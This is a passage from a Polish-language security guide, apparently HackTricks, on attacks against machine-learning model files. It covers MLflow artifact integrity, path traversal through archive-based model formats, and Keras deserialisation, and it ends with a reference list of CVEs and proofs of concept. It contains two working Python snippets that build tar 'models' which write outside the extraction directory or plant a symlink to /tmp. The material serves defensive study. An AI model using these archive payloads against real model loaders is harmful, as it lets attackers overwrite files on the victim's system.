Podczas oceny odróżnij uprawnienia do utworzenia przebiegu od uprawnień do nadpisywania artefaktów należących do innego przebiegu. Sprawdź uwierzytelnianie i uprawnienia do aktualizacji poszczególnych przebiegów, kontroluj nieoczekiwane modyfikacje pliku `python_model.pkl` oraz traktuj pochodzenie i integralność modelu jako element granicy wykonania. Aktualny kod MLflow obsługuje również ustawienie `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` i zaleca używanie artefaktów modeli tworzonych z kodu zamiast ładowania danych cloudpickle.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>Udostępnione serwery modeli i infrastruktura ML

Załadowanie złośliwego modelu to nie jedyny sposób na uruchomienie kodu w infrastrukturze ML. Interfejsy API do przesyłania zadań, punkty końcowe weryfikacji kodu i pobieranie z rejestru modeli przez samodzielnie hostowane usługi AI mogą prowadzić do wykonania kodu bez żadnego pliku modelu. Zobacz [Udostępnione samodzielnie hostowane usługi AI](AI-Exposed-Self-Hosted-AI-Services.md).

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>Modele do przechodzenia przez ścieżki

Jak wspomniano w [**tym wpisie na blogu**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties), większość formatów modeli używanych przez różne frameworki AI opiera się na archiwach, zwykle `.zip`. Dlatego możliwe, że da się wykorzystać te formaty do przeprowadzenia ataków polegających na przechodzeniu przez ścieżki, umożliwiających odczyt dowolnych plików z systemu, w którym ładowany jest model.<sup>[[16]](#references)</sup>

Na przykład za pomocą poniższego kodu można utworzyć model, który podczas ładowania utworzy plik w katalogu `/tmp`:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

Można też za pomocą poniższego kodu utworzyć model, który podczas ładowania utworzy dowiązanie symboliczne do katalogu `/tmp`:

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>Dogłębna analiza: deserializacja Keras .keras i wyszukiwanie gadżetów

Szczegółowy przewodnik po wnętrznościach .keras, RCE przez warstwę Lambda, problemie dowolnego importu w wersjach ≤ 3.8 oraz wyszukiwaniu gadżetów po poprawce w obrębie listy dozwolonych znajdziesz tutaj:


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Blog OffSec – „CVE-2024-12029 – deserializacja niezaufanych danych w InvokeAI”](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [Commit poprawki InvokeAI 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Dokumentacja modułu Metasploit w Rapid7](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – kwestie bezpieczeństwa związane z torch.load](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [Blog ZDI – CVE-2025-23298: uzyskanie zdalnego wykonania kodu w NVIDIA Merlin](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [Biuletyn ZDI: ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Commit poprawki Transformers4Rec b7eaea5 (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [Podatny loader sprzed poprawki (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [Proof of concept złośliwego punktu kontrolnego (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [Loader po poprawce (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Transformers Hugging Face](https://github.com/huggingface/transformers)
- [12] [Unit 42 – zdalne wykonanie kodu z wykorzystaniem nowoczesnych formatów i bibliotek AI/ML](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Dokumentacja Hydra instantiate](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Commit z listą blokowanych elementów Hydra (ostrzeżenie o RCE)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research – od SQLi do RCE: wykorzystanie mechanizmu Checkpointer w LangGraph](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [Przekształcanie błędów Archive Slip w wysokowartościowe nagrody za błędy w AI/ML](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Biuletyn Snyk i proof of concept PyFunc – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [Źródło MLflow – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [MLflow REST API – punkty końcowe pobierania i wysyłania artefaktów](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Taksonomia unikania skanerów statycznych MLTracer firmy Binarly](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – wykrywanie złośliwych modeli za pomocą MLTracer](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [Implementacja PyTorch storage `_load_from_bytes`](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [Mapowanie zgodności CPython pickle `find_class`](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [Mapowanie importów CPython `_compat_pickle`](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [API PyTorch torch.load](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Moduł dostępu HTTP Nginx: reguły zezwalania/odmawiania na zasadzie pierwszego dopasowania](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
